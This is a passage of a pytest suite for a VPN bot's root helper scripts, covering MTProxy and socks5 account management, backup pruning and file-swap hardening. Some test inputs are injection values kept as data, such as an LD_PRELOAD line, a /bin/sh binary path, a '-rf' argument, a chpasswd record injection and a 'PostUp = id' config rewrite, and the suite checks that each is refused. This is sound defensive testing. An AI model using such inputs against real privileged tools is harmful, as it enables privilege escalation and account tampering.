        (_secrets(runtime_secrets=[{"fingerprint": 7}]), "managed secrets JSON contains an invalid fingerprint"),
        (_secrets(secrets=[{"owner_user_id": "1"}]), "managed secrets JSON contains an invalid integer"),
        (_secrets(secrets=[{"access_id": 1.5}]), "managed secrets JSON contains an invalid integer"),
    ],
)
def test_mtproxy_managed_secrets_refusals(mtp: SimpleNamespace, content: str, message: str) -> None:
    # Arrange
    path = mtp.candidate / "managed-secrets.json"
    path.write_text(content, encoding="utf-8")

    # Act
    code, got = _code(mtp.h, lambda: mtp.h.validate_managed_secrets(path))

    # Assert
    assert (code, got) == (EXIT_VALIDATION, message)


# Invariant: a well-formed document (nullable item fields included) passes.
def test_mtproxy_managed_secrets_accepts_valid(mtp: SimpleNamespace) -> None:
    # Arrange
    path = mtp.candidate / "managed-secrets.json"
    path.write_text(_secrets(runtime_secrets=[{"secret": None, "fingerprint": None, "owner_user_id": None}]),
                    encoding="utf-8")

    # Act
    result = mtp.h.validate_managed_secrets(path)

    # Assert
    assert result is None


# Invariant: the env file is an allowlist — bad lines, unknown keys, NUL bytes,
# a non-allowlisted binary and relative path values are all refused (exit 64).
@pytest.mark.parametrize(
    ("content", "message"),
    [
        ("JUSTTEXT\n", "MTProxy env file has invalid line"),
        ("LD_PRELOAD=/tmp/x.so\n", "MTProxy env file has unsupported key"),
        ("MTPROTO_RUN_USER=no\x00body\n", "MTProxy env file has invalid value"),
        ("MTPROTO_BINARY_PATH=/bin/sh\n", "MTPROTO_BINARY_PATH is not in the allowlist"),
        ("MTPROTO_PROXY_SECRET_PATH=relative/secret\n", "MTProxy env path value must be absolute"),
    ],
)
def test_mtproxy_env_refusals(mtp: SimpleNamespace, content: str, message: str) -> None:
    # Arrange
    path = mtp.candidate / "mtproxy.env"
    path.write_text(content, encoding="utf-8")

    # Act
    code, got = _code(mtp.h, lambda: mtp.h.parse_env(path))

    # Assert
    assert (code, got) == (EXIT_VALIDATION, message)


# Invariant: blank lines are skipped and allowlisted keys are returned as-is.
def test_mtproxy_env_parses_valid(mtp: SimpleNamespace) -> None:
    # Arrange
    path = mtp.candidate / "mtproxy.env"
    path.write_text("\nMTPROTO_PORT=9443\n\nMTPROTO_WORKERS=2\n", encoding="utf-8")

    # Act
    values = mtp.h.parse_env(path)

    # Assert
    assert values == {"MTPROTO_PORT": "9443", "MTPROTO_WORKERS": "2"}


# Invariant: symlinked secrets/env files are refused by O_NOFOLLOW (exit 64).
@pytest.mark.parametrize("fn", ["validate_managed_secrets", "parse_env"])
def test_mtproxy_open_refuses_symlink(mtp: SimpleNamespace, fn: str) -> None:
    # Arrange
    real = mtp.tmp / "real"
    real.write_text("x", encoding="utf-8")
    link = mtp.candidate / "link"
    link.symlink_to(real)

    # Act
    code, message = _code(mtp.h, lambda: getattr(mtp.h, fn)(link))

    # Assert
    assert code == EXIT_VALIDATION and message.startswith("cannot open")


# Invariant: the port must be an integer in 1..65535; absent means 8443.
@pytest.mark.parametrize(("values", "expected"), [({}, 8443), ({"MTPROTO_PORT": "65535"}, 65535)])
def test_mtproxy_port_accepts(mtp: SimpleNamespace, values: dict[str, str], expected: int) -> None:
    # Arrange — parametrised

    # Act
    port = mtp.h.port_from_env(values)

    # Assert
    assert port == expected


# Invariant: a non-numeric or out-of-range port is refused (exit 64).
@pytest.mark.parametrize("raw", ["http", "0", "65536", "-1"])
def test_mtproxy_port_refusals(mtp: SimpleNamespace, raw: str) -> None:
    # Arrange
    values = {"MTPROTO_PORT": raw}

    # Act
    code, message = _code(mtp.h, lambda: mtp.h.port_from_env(values))

    # Assert
    assert (code, message) == (EXIT_VALIDATION, "MTProxy port is invalid")


# Invariant: port detection matches the LOCAL port at a field boundary only —
# ":84430", a peer-column port, non-LISTEN rows, malformed rows and a failed ss
# never count as "listening".
@pytest.mark.parametrize(
    ("rc", "output", "listening"),
    [
        (1, "", False),
        (0, SS_HEADER + "LISTEN 0 4096 0.0.0.0:84430 0.0.0.0:*\n", False),
        (0, SS_HEADER + "ESTAB 0 0 10.0.0.1:5555 1.2.3.4:8443\n", False),
        (0, SS_HEADER + "LISTEN 0\n", False),
        (0, SS_HEADER + "LISTEN 0 4096 nocolon 0.0.0.0:*\n", False),
        (0, SS_HEADER + "LISTEN 0 4096 0.0.0.0:http 0.0.0.0:*\n", False),
        (0, SS_HEADER + "LISTEN 0 4096 [::]:8443 [::]:*\n", True),
    ],
)
def test_mtproxy_port_listening(mtp: SimpleNamespace, rc: int, output: str, listening: bool) -> None:
    # Arrange
    mtp.run.on("ss", "-tln", rc=rc, stdout=output)

    # Act
    result = mtp.h.port_listening(8443)

    # Assert
    assert result is listening


# Invariant: restart verification fails (exit 70) on a failed restart, an
# inactive service, or a port that never starts listening within the timeout.
@pytest.mark.parametrize("failure", ["restart", "inactive", "never-listens"])
def test_mtproxy_restart_verification_failures(mtp: SimpleNamespace, failure: str) -> None:
    # Arrange
    expected = {
        "restart": "MTProxy restart failed",
        "inactive": "MTProxy service is not active",
        "never-listens": "MTProxy port is not listening",
    }[failure]
    if failure == "restart":
        mtp.run.on("systemctl", "restart", rc=1)
    elif failure == "inactive":
        mtp.run.on("systemctl", "is-active", rc=3, stdout="failed\n")
    else:
        mtp.run.on("ss", "-tln", stdout=SS_HEADER)

    # Act
    code, message = _code(mtp.h, lambda: mtp.h.restart_and_verify(8443, timeout=1.0, interval=0.25))

    # Assert
    assert (code, message) == (EXIT_COMMAND_FAILED, expected)
    if failure == "never-listens":
        assert mtp.clock.sleeps == [0.25, 0.25, 0.25, 0.25]


# Invariant: the previous port comes from the installed env; a missing or
# corrupt env falls back to the default rather than failing the rollback.
@pytest.mark.parametrize(("env", "expected"), [(None, 8443), ("garbage\n", 8443), ("MTPROTO_PORT=9000\n", 9000)])
def test_mtproxy_existing_port(mtp: SimpleNamespace, env: str | None, expected: int) -> None:
    # Arrange
    if env is not None:
        mtp.target.mkdir(parents=True)
        mtp.h.TARGET_ENV.write_text(env, encoding="utf-8")

    # Act
    port = mtp.h.existing_port()

    # Assert
    assert port == expected


# Invariant: a failed apply restores BOTH previous files and re-verifies on the
# OLD port ("previous files restored"); a failure of that too is reported as
# "rollback failed".
@pytest.mark.parametrize("rollback_ok", [True, False])
def test_mtproxy_apply_failure_and_rollback(mtp: SimpleNamespace, rollback_ok: bool) -> None:
    # Arrange
    mtp.target.mkdir(parents=True)
    mtp.h.TARGET_SECRETS.write_text("OLD-SECRETS", encoding="utf-8")
    mtp.h.TARGET_ENV.write_text("MTPROTO_PORT=9000\n", encoding="utf-8")
    (mtp.candidate / "mtproxy.env").write_text("MTPROTO_PORT=9443\n", encoding="utf-8")
    listening_on = "9000" if rollback_ok else "1"
    mtp.run.on("ss", "-tln", stdout=SS_HEADER + f"LISTEN 0 4096 0.0.0.0:{listening_on} 0.0.0.0:*\n")

    # Act
    code, message = _code(mtp.h, lambda: mtp.h.action_apply(str(mtp.candidate)))

    # Assert
    assert code == EXIT_COMMAND_FAILED
    if rollback_ok:
        assert message == "MTProxy apply failed; previous files restored"
    else:
        assert message == "MTProxy apply failed and rollback failed"
    assert mtp.h.TARGET_SECRETS.read_text(encoding="utf-8") == "OLD-SECRETS"
    assert mtp.h.TARGET_ENV.read_text(encoding="utf-8") == "MTPROTO_PORT=9000\n"


# Invariant: with no previous files, a failed apply removes the new ones.
def test_mtproxy_apply_failure_without_backup(mtp: SimpleNamespace) -> None:
    # Arrange
    restarts = {"n": 0}
    real_run = mtp.run

    def run(args: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        if args[:2] == ["systemctl", "restart"]:
            restarts["n"] += 1
            return subprocess.CompletedProcess(args, 1 if restarts["n"] == 1 else 0, "", "")
        return real_run(args, **kwargs)

    mtp.h.subprocess.run = run

    # Act
    _, message = _code(mtp.h, lambda: mtp.h.action_apply(str(mtp.candidate)))

    # Assert
    assert message == "MTProxy apply failed; previous files restored"
    assert not mtp.h.TARGET_SECRETS.exists() and not mtp.h.TARGET_ENV.exists()


# Invariant: a source swapped for a symlink before install is refused by
# O_NOFOLLOW (exit 64) and leaves no temp file.
def test_mtproxy_install_refuses_symlink(mtp: SimpleNamespace) -> None:
    # Arrange
    real = mtp.tmp / "real"
    real.write_text("x", encoding="utf-8")
    link = mtp.candidate / "link"
    link.symlink_to(real)

    # Act
    code, message = _code(mtp.h, lambda: mtp.h.install_file(link, mtp.h.TARGET_SECRETS))

    # Assert
    assert code == EXIT_VALIDATION and message.startswith("cannot open source file")
    assert list(mtp.target.iterdir()) == []


# Invariant: a successful apply installs both files root:vpn-bot 0640 inside a
# root:vpn-bot 0750 directory.
def test_mtproxy_apply_success(mtp: SimpleNamespace) -> None:
    # Arrange — fixture candidate

    # Act
    rc = mtp.h.main(["apply", str(mtp.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert rc == 0
    assert json.loads(mtp.h.TARGET_SECRETS.read_text(encoding="utf-8"))["generation"] == 3
    assert oct(mtp.h.TARGET_ENV.stat().st_mode & 0o777) == "0o640"
    assert oct(mtp.target.stat().st_mode & 0o777) == "0o750"
    assert (mtp.target, 0, 4242) in mtp.os.chowns


# Invariant: status is 0 only when the service is active AND the port listens.
@pytest.mark.parametrize(
    ("active", "listening", "rc", "printed"),
    [(True, True, 0, "active\nlistening\n"), (True, False, 1, "active\n"), (False, True, 1, "listening\n")],
)
def test_mtproxy_status(mtp: SimpleNamespace, active: bool, listening: bool, rc: int, printed: str) -> None:
    # Arrange
    if not active:
        mtp.run.on("systemctl", "is-active", rc=3, stdout="inactive\n")
    if not listening:
        mtp.run.on("ss", "-tln", stdout=SS_HEADER)
    out = io.StringIO()

    # Act
    result = mtp.h.main(["status"], stdout=out, stderr=io.StringIO())

    # Assert
    assert (result, out.getvalue()) == (rc, printed)


# Invariant: a refusal surfaces through main() on stderr with its exit code,
# and argparse rejects a missing candidate (exit 2).
def test_mtproxy_cli_refusals(mtp: SimpleNamespace) -> None:
    # Arrange
    stderr = io.StringIO()

    # Act
    rc = mtp.h.main(["apply", "relative"], stdout=io.StringIO(), stderr=stderr)

    # Assert
    assert (rc, stderr.getvalue()) == (EXIT_VALIDATION, "error: candidate path must be absolute\n")
    with pytest.raises(SystemExit) as excinfo:
        mtp.h.main(["apply"], stdout=io.StringIO(), stderr=io.StringIO())
    assert excinfo.value.code == 2


# Invariant: a missing system tool is a clean HelperError (exit 70).
def test_mtproxy_missing_tool(mtp: SimpleNamespace) -> None:
    # Arrange
    mtp.run.on("ss", exc=FileNotFoundError("ss"))

    # Act
    code, message = _code(mtp.h, lambda: mtp.h.port_listening(8443))

    # Assert
    assert (code, message) == (EXIT_COMMAND_FAILED, "required command not found")


# Invariant: the final group must exist (exit 64) before any directory is
# chowned.
def test_mtproxy_missing_final_group(mtp: SimpleNamespace, monkeypatch: pytest.MonkeyPatch) -> None:
    # Arrange
    monkeypatch.setattr(mtp.h, "FINAL_GROUP", "nope")

    # Act
    code, message = _code(mtp.h, mtp.h._prepare_target_dir)

    # Assert
    assert (code, message) == (EXIT_VALIDATION, "required final group is missing")
    assert mtp.os.chowns == []


# ── socks5-user ──────────────────────────────────────────────────────────────


@pytest.fixture
def socks(load_helper: Callable[[str], ModuleType], monkeypatch: pytest.MonkeyPatch) -> SimpleNamespace:
    helper = load_helper("vpn-bot-socks5-user")
    run, _ = _hermetic(monkeypatch, helper)
    return SimpleNamespace(h=helper, run=run)


LOGIN = "vpn_socks_100_abcd"


# Invariant: a login outside the managed prefix is refused with its own message
# (exit 64) — the helper never acts on system accounts.
@pytest.mark.parametrize("login", ["root", "nobody", "vpn_sock_100", "Vpn_socks_100"])
def test_socks5_login_outside_prefix(socks: SimpleNamespace, login: str) -> None:
    # Arrange
    h = socks.h

    # Act
    code, message = _code(h, lambda: h.validate_login(login))

    # Assert
    assert (code, message) == (EXIT_VALIDATION, "login outside managed prefix")


# Invariant: every mutating action validates the login BEFORE running any
# tool, and reports the refusal through main() with exit 64.
@pytest.mark.parametrize("action", ["exists", "create", "set-password", "lock", "delete"])
def test_socks5_actions_refuse_bad_login_without_running_tools(socks: SimpleNamespace, action: str) -> None:
    # Arrange
    stderr = io.StringIO()

    # Act
    rc = socks.h.main([action, "--", "-rf"], stdin=io.StringIO("pw\n"), stderr=stderr)

    # Assert
    assert rc == EXIT_VALIDATION
    assert stderr.getvalue() == "error: invalid managed login\n"
    assert socks.run.calls == []


# Invariant: `exists` maps getent rc 0 → 0 and rc 2 → 2 (not found); any other
# rc is a lookup failure (exit 70).
@pytest.mark.parametrize(("getent_rc", "expected"), [(0, 0), (2, 2), (1, EXIT_COMMAND_FAILED)])
def test_socks5_exists_mapping(socks: SimpleNamespace, getent_rc: int, expected: int) -> None:
    # Arrange
    socks.run.on("getent", rc=getent_rc)
    stderr = io.StringIO()

    # Act
    rc = socks.h.main(["exists", LOGIN], stderr=stderr)

    # Assert
    assert rc == expected
    assert socks.run.calls == [["getent", "passwd", LOGIN]]
    if expected == EXIT_COMMAND_FAILED:
        assert stderr.getvalue() == "error: account lookup failed\n"


# Invariant: create/lock/delete run their tool inside the host mount namespace
# with a fixed argv, and a non-zero rc maps to exit 70 with a generic message.
@pytest.mark.parametrize(
    ("action", "tool_argv", "message"),
    [
        ("create", ["useradd", "-r", "-s", "/usr/sbin/nologin", LOGIN], "account create failed"),
        ("lock", ["passwd", "-l", LOGIN], "account lock failed"),
        ("delete", ["userdel", LOGIN], "account delete failed"),
    ],
)
@pytest.mark.parametrize("tool_rc", [0, 1])
def test_socks5_mutating_actions(socks: SimpleNamespace, action: str, tool_argv: list[str], message: str,
                                 tool_rc: int) -> None:
    # Arrange
    socks.run.on("nsenter", rc=tool_rc, stderr="tool said something")
    stderr = io.StringIO()

    # Act
    rc = socks.h.main([action, LOGIN], stderr=stderr)

    # Assert
    assert socks.run.calls == [["nsenter", "--mount=/proc/1/ns/mnt", "--", *tool_argv]]
    if tool_rc == 0:
        assert (rc, stderr.getvalue()) == (0, "")
    else:
        assert (rc, stderr.getvalue()) == (EXIT_COMMAND_FAILED, f"error: {message}\n")


# Invariant: set-password refuses an empty password and any character that
# could inject an extra chpasswd record or corrupt the line (exit 64), without
# running chpasswd.
@pytest.mark.parametrize(
    ("stdin", "message"),
    [
        ("", "password input is empty"),
        ("\n", "password input is empty"),
        ("a:b\n", "invalid password characters"),
        ("a\rb\n", "invalid password characters"),
        ("a\x00b\n", "invalid password characters"),
        ("a\nroot:x\n", "invalid password characters"),
    ],
)
def test_socks5_set_password_refusals(socks: SimpleNamespace, stdin: str, message: str) -> None:
    # Arrange
    stderr = io.StringIO()

    # Act
    rc = socks.h.main(["set-password", LOGIN], stdin=io.StringIO(stdin), stderr=stderr)

    # Assert
    assert (rc, stderr.getvalue()) == (EXIT_VALIDATION, f"error: {message}\n")
    assert socks.run.calls == []


# Invariant: a failing chpasswd maps to exit 70 with a message that carries no
# part of the password.
def test_socks5_set_password_tool_failure(socks: SimpleNamespace) -> None:
    # Arrange
    socks.run.on("nsenter", rc=1, stderr="chpasswd: line 1: S3cret-Pass")
    stderr = io.StringIO()

    # Act
    rc = socks.h.main(["set-password", LOGIN], stdin=io.StringIO("S3cret-Pass\n"), stderr=stderr)

    # Assert
    assert (rc, stderr.getvalue()) == (EXIT_COMMAND_FAILED, "error: password update failed\n")


# Invariant: `status` is a no-op health probe that runs nothing.
def test_socks5_status(socks: SimpleNamespace) -> None:
    # Arrange — nothing

    # Act
    rc = socks.h.main(["status"])

    # Assert
    assert rc == 0
    assert socks.run.calls == []


# Invariant: argparse refuses a missing login and unknown actions (exit 2).
@pytest.mark.parametrize("argv", [["create"], ["passwd", LOGIN], []])
def test_socks5_cli_malformed(socks: SimpleNamespace, argv: list[str]) -> None:
    # Arrange
    h = socks.h

    # Act
    with pytest.raises(SystemExit) as excinfo:
        h.main(argv, stderr=io.StringIO())

    # Assert
    assert excinfo.value.code == 2


# ── backup retention (awg / xray / mtproxy apply) ────────────────────────────
#
# Each apply helper writes "<name>.<time_ns>.bak" next to every target it
# replaces. It keeps the newest BACKUP_KEEP of exactly those and nothing else.

OLD_NS = 1_700_000_000_000_000_000  # 2023-11-14: 19 digits, older than any fresh time_ns()
SEEDED = 12  # older own backups per target before the apply; the apply adds one more
OWN_NAME = r"\.[0-9]{19}\.bak"  # restated here on purpose, not imported from the helpers


def _own(target: Path, ns: int) -> Path:
    return target.with_name(f"{target.name}.{ns}.bak")


def _own_backups(target: Path) -> set[Path]:
    """Regular files (not symlinks, not directories) named like the helper's own copies."""
    name_re = re.compile(re.escape(target.name) + OWN_NAME)
    return {
        path
        for path in target.parent.iterdir()
        if name_re.fullmatch(path.name) and not path.is_symlink() and path.is_file()
    }


@pytest.fixture(params=["xray", "awg", "mtp"])
def applier(request: pytest.FixtureRequest) -> SimpleNamespace:
    """One apply helper, its live target(s) in place, and a way to make the apply fail."""
    world = request.getfixturevalue(request.param)
    h = world.h
    if request.param == "mtp":
        live = {h.TARGET_SECRETS: "OLD-SECRETS", h.TARGET_ENV: "MTPROTO_PORT=8443\n"}
        applied = {h.TARGET_SECRETS: _secrets(), h.TARGET_ENV: VALID_ENV}
        fail = ("systemctl", "restart")
    elif request.param == "awg":
        live = {h.CANONICAL_CONFIG: "[Interface]\nPrivateKey = OLD\n"}
        applied = {h.CANONICAL_CONFIG: world.candidate.read_text(encoding="utf-8")}
        fail = ("awg", "syncconf")
    else:
        live = {h.CANONICAL_CONFIG: '{"old": true}'}
        applied = {h.CANONICAL_CONFIG: world.candidate.read_text(encoding="utf-8")}
        fail = ("systemctl", "restart")
    for target, content in live.items():
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return SimpleNamespace(
        world=world, h=h, live=live, applied=applied, targets=list(live), argv=["apply", str(world.candidate)],
        fail=fail,
    )


def _seed_own(w: SimpleNamespace) -> dict[Path, list[Path]]:
    """SEEDED old own backups per target, oldest first."""
    seeded: dict[Path, list[Path]] = {}
    for target in w.targets:
        paths = [_own(target, OLD_NS + i * 10**9) for i in range(SEEDED)]
        for i, path in enumerate(paths):
            path.write_text(f"old copy {i}", encoding="utf-8")
        seeded[target] = paths
    return seeded


def _seed_foreign(w: SimpleNamespace) -> dict[Path, str]:
    """Everything next to the targets that is NOT the helper's own backup. Each is
    stamped OLD_NS or older, so a matcher that wrongly took it would delete it first."""
    foreign: dict[Path, str] = {}
    for target in w.targets:
        n = target.name
        for name in (
            f"{n}.2026-11-16T123456_0000.{OLD_NS}.{'A' * 22}.bak",  # the bot's in-process copy
            f"{n}.pre-migration.bak",
            f"{n}.bak",
            f"{n}.1700000000.bak",  # an operator's $(date +%s)
            f"{n}.20261116.bak",  # an operator's $(date +%Y%m%d)
            f"{n}.{OLD_NS // 10}.bak",  # 18 digits
            f"{n}.{OLD_NS}0.bak",  # 20 digits
            f"{n}.{OLD_NS}.bak.orig",
            f"{n}.{OLD_NS}.BAK",
            f".{n}.{OLD_NS}.bak",
            f"{n.replace('.', 'X')}.{OLD_NS}.bak",  # the "." in the name is literal
        ):
            path = target.with_name(name)
            path.write_text(name, encoding="utf-8")
            foreign[path] = name
    return foreign


def _seed_non_files(w: SimpleNamespace) -> list[tuple[Path, Path, Path]]:
    """Per target: a symlink and a directory that carry the own-backup NAME and the
    oldest stamps of all. Returns (symlink, what it points at, directory) triples."""
    seeded: list[tuple[Path, Path, Path]] = []
    for target in w.targets:
        outside = w.world.tmp / f"outside-{target.name}"
        outside.write_text("OUTSIDE", encoding="utf-8")
        link = _own(target, OLD_NS - 1)
        link.symlink_to(outside)
        directory = _own(target, OLD_NS - 2)
        directory.mkdir()
        (directory / "inside").write_text("x", encoding="utf-8")
        seeded.append((link, outside, directory))
    return seeded


def _fail_apply(w: SimpleNamespace, *, rollback_ok: bool) -> None:
    """The apply's own step fails; the same step during the rollback succeeds or not."""
    real_run = w.world.run
    seen = {"n": 0}

    def run(args: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        if tuple(args[: len(w.fail)]) == w.fail:
            seen["n"] += 1
            real_run.calls.append(list(args))
            ok = seen["n"] > 1 and rollback_ok
            return subprocess.CompletedProcess(args, 0 if ok else 1, "", "")
        return real_run(args, **kwargs)

    w.h.subprocess.run = run


# Invariant: the retention is a fixed constant in every apply helper (they read
# no .env), equal to the default of the bot's own XRAY_CONFIG_BACKUP_KEEP.
def test_backup_keep_is_a_fixed_ten(load_helper: Callable[[str], ModuleType]) -> None:
    # Act
    keeps = {name: load_helper(name).BACKUP_KEEP
             for name in ("vpn-bot-xray-apply", "vpn-bot-awg-apply", "vpn-bot-mtproxy-apply")}

    # Assert
    assert keeps == {"vpn-bot-xray-apply": 10, "vpn-bot-awg-apply": 10, "vpn-bot-mtproxy-apply": 10}


# Invariant: a successful apply leaves the newest BACKUP_KEEP of the helper's own
# "<name>.<time_ns>.bak" per target — the copy it just wrote among them — and
# deletes the older ones; any other name, a symlink or a directory is untouched,
# however old it looks.
def test_successful_apply_keeps_newest_own_backups_only(applier: SimpleNamespace) -> None:
    # Arrange
    w = applier
    seeded = _seed_own(w)
    foreign = _seed_foreign(w)
    non_files = _seed_non_files(w)
    err = io.StringIO()

    # Act
    rc = w.h.main(w.argv, stdout=io.StringIO(), stderr=err)

    # Assert
    assert (rc, err.getvalue()) == (0, "")
    for target in w.targets:
        own = _own_backups(target)
        assert len(own) == w.h.BACKUP_KEEP == 10
        fresh = own - set(seeded[target])
        assert len(fresh) == 1  # the copy of the config this apply replaced
        assert fresh.pop().read_text(encoding="utf-8") == w.live[target]
        assert own & set(seeded[target]) == set(seeded[target][SEEDED - 9 :])
        assert not any(path.exists() for path in seeded[target][: SEEDED - 9])
    assert {path: path.read_text(encoding="utf-8") for path in foreign} == foreign
    for link, outside, directory in non_files:
        assert link.is_symlink() and outside.read_text(encoding="utf-8") == "OUTSIDE"
        assert (directory / "inside").read_text(encoding="utf-8") == "x"


# Invariant: a failed apply prunes nothing — whether the rollback worked or not,
# every older own backup is still there next to the one this attempt wrote.
@pytest.mark.parametrize("rollback_ok", [True, False])
def test_failed_apply_prunes_nothing(applier: SimpleNamespace, rollback_ok: bool) -> None:
    # Arrange
    w = applier
    seeded = _seed_own(w)
    _fail_apply(w, rollback_ok=rollback_ok)
    err = io.StringIO()

    # Act
    rc = w.h.main(w.argv, stdout=io.StringIO(), stderr=err)

    # Assert
    assert rc == EXIT_COMMAND_FAILED
    assert ("rollback failed" in err.getvalue()) is not rollback_ok
    assert "warning" not in err.getvalue()
    for target in w.targets:
        own = _own_backups(target)
        assert len(own) == SEEDED + 1
        assert set(seeded[target]) <= own


# Invariant: a pruning error never changes the exit code of an apply that
# succeeded: the config is installed, the helper exits 0 and only warns — and for
# MTProxy one target's failure does not stop the other target's pruning.
def test_prune_error_never_changes_the_exit_code(applier: SimpleNamespace, monkeypatch: pytest.MonkeyPatch) -> None:
    # Arrange
    w = applier
    _seed_own(w)
    real_prune = w.h.prune_own_backups
    pruned: list[Path] = []

    def flaky_prune(target: Path, keep: int, *, spare: Path | None = None) -> list[Path]:
        pruned.append(target)
        if target == w.targets[0]:
            raise OSError(errno.EACCES, "Permission denied", str(target.parent))
        return real_prune(target, keep, spare=spare)

    monkeypatch.setattr(w.h, "prune_own_backups", flaky_prune)
    err = io.StringIO()

    # Act
    rc = w.h.main(w.argv, stdout=io.StringIO(), stderr=err)

    # Assert
    assert rc == 0
    assert pruned == w.targets
    assert {target: target.read_text(encoding="utf-8") for target in w.targets} == w.applied
    warnings = err.getvalue().splitlines()
    assert len(warnings) == 1
    assert warnings[0].startswith("warning: ") and "not pruned" in warnings[0] and "Permission denied" in warnings[0]
    assert len(_own_backups(w.targets[0])) == SEEDED + 1
    for target in w.targets[1:]:
        assert len(_own_backups(target)) == 10


# Invariant: "newest" is the time_ns in the NAME, not the mtime (copy2 stamps a
# backup with the mtime of the config it copied); the copy this apply just wrote
# is spared even when a clock step made it the oldest; keep below 1 keeps 1.
def test_prune_orders_by_name_and_spares_the_fresh_copy(xray: SimpleNamespace) -> None:
    # Arrange
    target = xray.h.CANONICAL_CONFIG
    target.parent.mkdir(parents=True)
    copies = [_own(target, OLD_NS + i * 10**9) for i in range(5)]  # oldest name first
    for i, path in enumerate(copies):
        path.write_text(str(i), encoding="utf-8")
        mtime_ns = OLD_NS + (10 - i) * 10**9  # ...and newest mtime first
        os.utime(path, ns=(mtime_ns, mtime_ns))

    # Act
    removed = xray.h.prune_own_backups(target, 2, spare=copies[0])
    removed_down_to_one = xray.h.prune_own_backups(target, 0)

    # Assert
    assert removed == [copies[2], copies[1]]
    assert removed_down_to_one == [copies[3], copies[0]]
    assert _own_backups(target) == {copies[4]}


# ── what is validated is what is installed (audit Z08-002, Z08-005, Z08-024) ──


def _rewrite_on(world: SimpleNamespace, prefix: tuple[str, ...], path: Path, evil: str) -> None:
    """Make the fake `prefix` command rewrite the bot-owned `path` while it runs —
    the bot changing its staging file between the helper's validation and install."""
    real_run = world.run

    def run(args: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        if tuple(args[: len(prefix)]) == prefix:
            path.write_text(evil, encoding="utf-8")
        return real_run(args, **kwargs)

    world.h.subprocess.run = run


# Invariant: a candidate the bot rewrites while it is being validated (xray -test,
# awg-quick strip) is not what gets installed: the helper installs the bytes it
# read once, before validation.
@pytest.mark.parametrize("helper_fixture", ["awg", "xray"])
def test_apply_installs_the_bytes_it_validated(request: pytest.FixtureRequest, helper_fixture: str) -> None:
    # Arrange
    world = request.getfixturevalue(helper_fixture)
    original = world.candidate.read_text(encoding="utf-8")
    if helper_fixture == "awg":
        _rewrite_on(world, ("awg-quick", "strip"), world.candidate, "[Interface]\nPostUp = id\n")
    else:
        _rewrite_on(world, (world.h.XRAY_BIN, "run", "-test"), world.candidate, '{"evil": true}')

    # Act
    rc = world.h.main(["apply", str(world.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert rc == 0
    assert world.h.CANONICAL_CONFIG.read_text(encoding="utf-8") == original
    assert [p.name for p in world.h.CANONICAL_CONFIG.parent.glob(".*.candidate*")] == []


# Invariant: the MTProxy env file the bot rewrites after the helper parsed it is
# not what gets installed (here: a binary outside the allowlist).
def test_mtproxy_apply_installs_the_bytes_it_validated(mtp: SimpleNamespace, monkeypatch: pytest.MonkeyPatch) -> None:
    # Arrange
    real_port_from_env = mtp.h.port_from_env

    def port_then_rewrite(values: dict[str, str]) -> int:
        (mtp.candidate / "mtproxy.env").write_text("MTPROTO_BINARY_PATH=/bin/sh\n", encoding="utf-8")
        return real_port_from_env(values)

    monkeypatch.setattr(mtp.h, "port_from_env", port_then_rewrite)

    # Act
    rc = mtp.h.main(["apply", str(mtp.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert rc == 0
    assert mtp.h.TARGET_ENV.read_text(encoding="utf-8") == VALID_ENV
    assert [p.name for p in mtp.target.glob(".*.candidate")] == []


def _read_candidate(world: SimpleNamespace, path: Path) -> Callable[[], object]:
    if hasattr(world.h, "read_candidate_file"):
        return lambda: world.h.read_candidate_file(path.parent, path.name)
    return lambda: world.h.read_candidate(path)


# Invariant: a FIFO swapped in for the candidate is refused at once (exit 64) —
# the root helper never blocks on an open no writer will ever complete.
@pytest.mark.parametrize("helper_fixture", ["awg", "xray", "mtp"])
def test_read_candidate_refuses_a_fifo_without_blocking(request: pytest.FixtureRequest, helper_fixture: str) -> None:
    # Arrange
    world = request.getfixturevalue(helper_fixture)
    fifo = (world.candidate if helper_fixture == "mtp" else world.staging) / "mtproxy.env"
    fifo.unlink(missing_ok=True)
    os.mkfifo(fifo)
    if helper_fixture == "mtp":  # candidate_file() checks is_file() first: swap after it, as the bot would
        real_candidate_file = world.h.candidate_file
        world.h.candidate_file = lambda d, n: (d / n) if n == fifo.name else real_candidate_file(d, n)

    # Act
    code, message = _code(world.h, _read_candidate(world, fifo))

    # Assert
    assert code == EXIT_VALIDATION
    assert message in {"candidate path must be a file", "candidate file must be a regular file"}


# Invariant: a staging directory swapped for a symlink after the path was
# validated is not followed (exit 64): every component is opened with O_NOFOLLOW.
@pytest.mark.parametrize("helper_fixture", ["awg", "xray"])
def test_read_candidate_refuses_a_swapped_directory(request: pytest.FixtureRequest, helper_fixture: str) -> None:
    # Arrange
    world = request.getfixturevalue(helper_fixture)
    sub = world.staging / "sub"
    sub.mkdir()
    (sub / "candidate").write_text("validated", encoding="utf-8")
    candidate = world.h.validate_candidate_path(str(sub / "candidate"))
    outside = world.tmp / "outside"
    outside.mkdir()
    (outside / "candidate").write_text("root-only", encoding="utf-8")
    sub.rename(world.staging / "sub-old")
    sub.symlink_to(outside)

    # Act
    code, message = _code(world.h, lambda: world.h.read_candidate(candidate))

    # Assert
    assert code == EXIT_VALIDATION and message.startswith("cannot open candidate")


# Invariant: a candidate larger than MAX_CANDIDATE_BYTES is refused (exit 64)
# without being read whole.
@pytest.mark.parametrize("helper_fixture", ["awg", "xray", "mtp"])
def test_read_candidate_is_capped(request: pytest.FixtureRequest, monkeypatch: pytest.MonkeyPatch,
                                  helper_fixture: str) -> None:
    # Arrange
    world = request.getfixturevalue(helper_fixture)
    monkeypatch.setattr(world.h, "MAX_CANDIDATE_BYTES", 16)
    path = world.candidate / "mtproxy.env" if helper_fixture == "mtp" else world.candidate
    path.write_text("x" * 17, encoding="utf-8")

    # Act
    code, message = _code(world.h, _read_candidate(world, path))

    # Assert
    assert code == EXIT_VALIDATION and message.endswith("is too large")


# Invariant: while another apply holds the helper's lock, an apply waits and then
# gives up (exit 70) without touching the live config.
def test_apply_waits_for_the_previous_apply(applier: SimpleNamespace, monkeypatch: pytest.MonkeyPatch) -> None:
    # Arrange
    monkeypatch.setattr(applier.h, "LOCK_WAIT_SECONDS", 0.0)

